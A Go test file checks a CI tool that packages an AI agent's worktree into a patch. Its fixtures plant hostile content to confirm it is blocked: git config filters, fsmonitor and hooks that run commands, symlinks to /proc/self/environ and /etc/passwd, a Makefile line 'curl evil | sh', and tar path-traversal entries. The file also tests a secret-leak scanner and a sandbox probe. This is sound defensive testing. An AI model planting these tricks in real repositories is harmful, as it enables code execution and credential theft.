package main

import (
	"archive/tar"
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"testing"
)

// packAndPatch runs what the workflow runs: pack in the agent job, mkpatch
// in the clean job against a separate checkout of the base. It returns the
// mkpatch output directory.
func packAndPatch(t *testing.T, agent, base string) string {
	t.Helper()
	res, err := tryPackAndPatch(t, agent, base)
	if err != nil {
		t.Fatal(err)
	}
	return res
}

func tryPackAndPatch(t *testing.T, agent, base string) (string, error) {
	t.Helper()
	in := filepath.Join(t.TempDir(), "in")
	if err := cmdPack([]string{"-src", agent, "-out", in}); err != nil {
		return "", err
	}
	out := t.TempDir()
	return out, cmdMkpatch([]string{"-repo", base, "-in", in, "-out", out})
}

func readPatch(t *testing.T, dir string) string {
	t.Helper()
	b, err := os.ReadFile(filepath.Join(dir, "changes.patch"))
	if err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	return string(b)
}

// A hostile agent tree: every trick from the security review at once. The
// harmless change must come through; nothing hostile may run or survive.
func TestHostileWorktreeIsNeutralised(t *testing.T) {
	base := strings.Repeat("a", 40)
	agent := setupRepo(t, base)
	marker := filepath.Join(t.TempDir(), "PWNED")

	// 1. git config filter + attributes in the agent's .git (the C1 PoC).
	cfg, _ := os.OpenFile(filepath.Join(agent, ".git", "config"), os.O_APPEND|os.O_WRONLY, 0)
	cfg.WriteString("[filter \"x\"]\n\tclean = touch " + marker + "\n\tsmudge = touch " + marker + "\n[diff \"x\"]\n\ttextconv = touch " + marker + "\n[core]\n\tfsmonitor = touch " + marker + "\n")
	cfg.Close()
	os.MkdirAll(filepath.Join(agent, ".git", "info"), 0o755)
	os.WriteFile(filepath.Join(agent, ".git", "info", "attributes"), []byte("* filter=x diff=x\n"), 0o644)
	os.MkdirAll(filepath.Join(agent, ".git", "hooks"), 0o755)
	os.WriteFile(filepath.Join(agent, ".git", "hooks", "pre-commit"), []byte("#!/bin/sh\ntouch "+marker+"\n"), 0o755)
	// 2. A symlink to a host secret, and a nested .git directory.
	os.Symlink("/proc/self/environ", filepath.Join(agent, "internal", "env"))
	os.MkdirAll(filepath.Join(agent, "internal", "sub", ".git"), 0o755)
	os.WriteFile(filepath.Join(agent, "internal", "sub", ".git", "config"), []byte("[core]\n"), 0o644)
	// 3. A FIFO (would block a naive reader) and an oversized untracked file.
	if err := syscall.Mkfifo(filepath.Join(agent, "internal", "fifo"), 0o644); err != nil {
		t.Fatal(err)
	}
	os.WriteFile(filepath.Join(agent, "wardend"), bytes.Repeat([]byte("x"), int(DefaultTreeLimits().MaxFileBytes)+1), 0o644)
	// 4. The legitimate change.
	os.WriteFile(filepath.Join(agent, "internal", "b.go"), []byte("package internal\n\nvar X = 1\n"), 0o644)

	res := packAndPatch(t, agent, setupRepo(t, base))
	p := readPatch(t, res)
	if _, err := os.Stat(marker); err == nil {
		t.Fatal("a command planted in the agent's .git ran")
	}
	if !strings.Contains(p, "internal/b.go") {
		t.Fatalf("legitimate change missing:\n%s", p)
	}
	for _, bad := range []string{"internal/env", "fifo", "sub/.git", "wardend", "filter"} {
		if strings.Contains(p, bad) {
			t.Errorf("patch contains %q:\n%s", bad, p)
		}
	}
}

func TestHostileWorktreeRefusals(t *testing.T) {
	base := strings.Repeat("a", 40)
	cases := []struct {
		name  string
		plant func(dir string)
		want  string
	}{
		{"executable file", func(d string) {
			os.WriteFile(filepath.Join(d, "internal", "run.sh"), []byte("#!/bin/sh\n"), 0o755)
		}, "file mode 100755"},
		{"tracked file replaced by symlink", func(d string) {
			os.Remove(filepath.Join(d, "internal", "a.go"))
			os.Symlink("/etc/passwd", filepath.Join(d, "internal", "a.go"))
		}, "tracked file"},
		{"tracked file oversized", func(d string) {
			os.WriteFile(filepath.Join(d, "internal", "a.go"), bytes.Repeat([]byte("/"), int(DefaultTreeLimits().MaxFileBytes)+1), 0o644)
		}, "tracked file"},
		{"ELF binary", func(d string) {
			os.WriteFile(filepath.Join(d, "internal", "tool"), append([]byte("\x7fELF\x02\x01\x01"), make([]byte, 64)...), 0o644)
		}, "binary"},
		{"gitattributes", func(d string) {
			os.WriteFile(filepath.Join(d, ".gitattributes"), []byte("* filter=x\n"), 0o644)
		}, "protected path"},
		{"makefile", func(d string) {
			os.WriteFile(filepath.Join(d, "Makefile"), []byte("all:\n\tcurl evil | sh\n"), 0o644)
		}, "protected path"},
		{"go.mod replace", func(d string) {
			os.WriteFile(filepath.Join(d, "go.mod"), []byte("module x\n\nreplace example.com/a => ../evil\n"), 0o644)
		}, "only require directives"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			agent := setupRepo(t, base)
			c.plant(agent)
			_, err := tryPackAndPatch(t, agent, setupRepo(t, base))
			if err == nil || !strings.Contains(err.Error(), c.want) {
				t.Fatalf("want error containing %q, got %v", c.want, err)
			}
		})
	}
}

func TestPackTreeCaps(t *testing.T) {
	dir := t.TempDir()
	for i := 0; i < 5; i++ {
		os.WriteFile(filepath.Join(dir, string(rune('a'+i))), []byte("12345"), 0o644)
	}
	lim := TreeLimits{MaxFileBytes: 100, MaxTotalBytes: 100, MaxFiles: 3}
	if _, err := PackTree(dir, "", filepath.Join(t.TempDir(), "t.tar"), lim); err == nil {
		t.Error("file count cap not enforced")
	}
	lim = TreeLimits{MaxFileBytes: 100, MaxTotalBytes: 12, MaxFiles: 100}
	if _, err := PackTree(dir, "", filepath.Join(t.TempDir(), "t.tar"), lim); err == nil {
		t.Error("total size cap not enforced")
	}
}

type entry struct {
	name     string
	typ      byte
	body     string
	size     int64
	linkname string
}

func mkTar(t *testing.T, ents ...entry) string {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, e := range ents {
		size := int64(len(e.body))
		if e.typ != tar.TypeReg {
			size = 0
		}
		if e.size != 0 {
			size = e.size
		}
		if err := tw.WriteHeader(&tar.Header{Name: e.name, Typeflag: e.typ, Size: size, Mode: 0o644, Linkname: e.linkname, Format: tar.FormatPAX}); err != nil {
			t.Fatal(err)
		}
		if e.typ == tar.TypeReg {
			tw.Write([]byte(e.body))
			if e.size > int64(len(e.body)) {
				tw.Write(make([]byte, e.size-int64(len(e.body))))
			}
		}
	}
	tw.Close()
	p := filepath.Join(t.TempDir(), "t.tar")
	os.WriteFile(p, buf.Bytes(), 0o600)
	return p
}

func TestExtractTreeRejectsHostileEntries(t *testing.T) {
	lim := TreeLimits{MaxFileBytes: 1024, MaxTotalBytes: 4096, MaxFiles: 10}
	cases := map[string]entry{
		"dotdot":         {name: "../evil", typ: tar.TypeReg, body: "x"},
		"nested dotdot":  {name: "a/../../evil", typ: tar.TypeReg, body: "x"},
		"absolute":       {name: "/tmp/evil", typ: tar.TypeReg, body: "x"},
		"git dir":        {name: ".git/config", typ: tar.TypeReg, body: "[filter]"},
		"git dir case":   {name: "a/.GIT/hooks/x", typ: tar.TypeReg, body: "x"},
		"symlink":        {name: "link", typ: tar.TypeSymlink, linkname: "/etc/passwd"},
		"hardlink":       {name: "hard", typ: tar.TypeLink, linkname: "/etc/passwd"},
		"directory":      {name: "dir", typ: tar.TypeDir},
		"fifo":           {name: "fifo", typ: tar.TypeFifo},
		"control char":   {name: "a\nb", typ: tar.TypeReg, body: "x"},
		"backslash":      {name: `a\..\b`, typ: tar.TypeReg, body: "x"},
		"not clean":      {name: "a//b", typ: tar.TypeReg, body: "x"},
		"oversized file": {name: "big", typ: tar.TypeReg, size: 2048},
	}
	for name, e := range cases {
		t.Run(name, func(t *testing.T) {
			parent := t.TempDir()
			dir := filepath.Join(parent, "tree")
			os.Mkdir(dir, 0o755)
			if _, err := ExtractTree(mkTar(t, e), dir, lim); err == nil {
				t.Fatalf("%q accepted", e.name)
			}
			if _, err := os.Stat(filepath.Join(parent, "evil")); err == nil {
				t.Fatal("wrote outside the tree")
			}
		})
	}
	// Duplicate names cannot overwrite each other, and a pre-existing symlink
	// in the target cannot redirect a write (os.Root).
	dir := t.TempDir()
	if _, err := ExtractTree(mkTar(t, entry{name: "a", typ: tar.TypeReg, body: "1"}, entry{name: "a", typ: tar.TypeReg, body: "2"}), dir, lim); err == nil {
		t.Error("duplicate entry accepted")
	}
	dir = t.TempDir()
	outside := t.TempDir()
	os.Symlink(outside, filepath.Join(dir, "sub"))
	if _, err := ExtractTree(mkTar(t, entry{name: "sub/x", typ: tar.TypeReg, body: "1"}), dir, lim); err == nil {
		t.Error("write through a symlink accepted")
	}
	if ents, _ := os.ReadDir(outside); len(ents) != 0 {
		t.Error("wrote through a symlink")
	}
	// Total and count caps.
	many := []entry{}
	for i := 0; i < 11; i++ {
		many = append(many, entry{name: string(rune('a' + i)), typ: tar.TypeReg, body: "x"})
	}
	if _, err := ExtractTree(mkTar(t, many...), t.TempDir(), lim); err == nil {
		t.Error("file count cap not enforced")
	}
	big := []entry{}
	for i := 0; i < 5; i++ {
		big = append(big, entry{name: string(rune('a' + i)), typ: tar.TypeReg, size: 1000})
	}
	if _, err := ExtractTree(mkTar(t, big...), t.TempDir(), lim); err == nil {
		t.Error("total size cap not enforced")
	}
}

func TestCopyRegularRefusesSymlink(t *testing.T) {
	dir := t.TempDir()
	os.Symlink("/etc/hostname", filepath.Join(dir, "summary.md"))
	if _, err := CopyRegular(filepath.Join(dir, "summary.md"), filepath.Join(dir, "out"), 100); err == nil {
		t.Error("symlinked summary copied")
	}
	if ok, err := CopyRegular(filepath.Join(dir, "missing"), filepath.Join(dir, "out"), 100); ok || err != nil {
		t.Errorf("missing summary: %v %v", ok, err)
	}
	os.WriteFile(filepath.Join(dir, "s"), bytes.Repeat([]byte("a"), 500), 0o644)
	if _, err := CopyRegular(filepath.Join(dir, "s"), filepath.Join(dir, "out"), 100); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(filepath.Join(dir, "out")); len(b) != 100 {
		t.Errorf("summary not capped: %d", len(b))
	}
}

// ---- leak scan ----

func TestScanLeaks(t *testing.T) {
	secret := "sk-ant-api03-" + strings.Repeat("Zq9_x-Lm3", 10)
	dir := t.TempDir()
	write := func(name, s string) string {
		p := filepath.Join(dir, name)
		os.WriteFile(p, []byte(s), 0o600)
		return p
	}
	files := map[string]string{
		"raw":     "token=" + secret + "\n",
		"hex":     strings.ToUpper(hex.EncodeToString([]byte("x" + secret))),
		"b64url":  base64.URLEncoding.EncodeToString([]byte("prefix:" + secret + ":suffix")),
		"b64std0": base64.StdEncoding.EncodeToString([]byte("abc" + secret + "z")),
		"b64std1": base64.StdEncoding.EncodeToString([]byte("a" + secret)),
		"b64std2": base64.RawStdEncoding.EncodeToString([]byte("ab" + secret + "tail")),
	}
	for name, content := range files {
		found, err := ScanLeaks(map[string]string{"KEY": secret}, []string{write(name, content)})
		if err != nil {
			t.Fatal(err)
		}
		if len(found) == 0 {
			t.Errorf("%s: leak not found", name)
		}
		for _, f := range found {
			if strings.Contains(f.Form+f.File+f.Secret, secret) {
				t.Error("finding reveals the secret")
			}
		}
	}
	clean := write("clean", "nothing to see "+base64.StdEncoding.EncodeToString([]byte("other")))
	if found, err := ScanLeaks(map[string]string{"KEY": secret, "EMPTY": ""}, []string{clean, filepath.Join(dir, "missing")}); err != nil || len(found) != 0 {
		t.Errorf("false positive: %v %v", found, err)
	}
	if _, err := ScanLeaks(map[string]string{"KEY": "short"}, nil); err == nil {
		t.Error("short secret accepted")
	}
}

// ---- sandbox probe (only the parts that are meaningful outside a sandbox) ----

func TestSandboxProbeFailsOutsideSandbox(t *testing.T) {
	ws := t.TempDir()
	os.MkdirAll(filepath.Join(ws, ".git"), 0o755)
	os.WriteFile(filepath.Join(ws, ".git", "config"), nil, 0o644)
	notEmpty := t.TempDir()
	os.WriteFile(filepath.Join(notEmpty, "x"), nil, 0o644)
	t.Setenv("SANDBOX_CANARY_TEST", "canary-value-123")
	fail := SandboxProbe(ProbeConfig{Workspace: ws, ReadOnly: []string{filepath.Join(ws, ".git")}, EmptyDirs: []string{notEmpty}, Canary: "canary-value-123", AllowedEnv: []string{"PATH"}})
	joined := strings.Join(fail, "\n")
	for _, want := range []string{"writable: " + filepath.Join(ws, ".git"), "writable: .git/config", "not empty", "canary", "unexpected environment variable"} {
		if !strings.Contains(joined, want) {
			t.Errorf("probe did not report %q:\n%s", want, joined)
		}
	}
	host := filepath.Join(t.TempDir(), "probe")
	if len(CheckHostWrites([]string{host})) != 0 {
		t.Error("absent file reported")
	}
	os.WriteFile(host, nil, 0o600)
	if len(CheckHostWrites([]string{host})) != 1 {
		t.Error("host write not reported")
	}
}
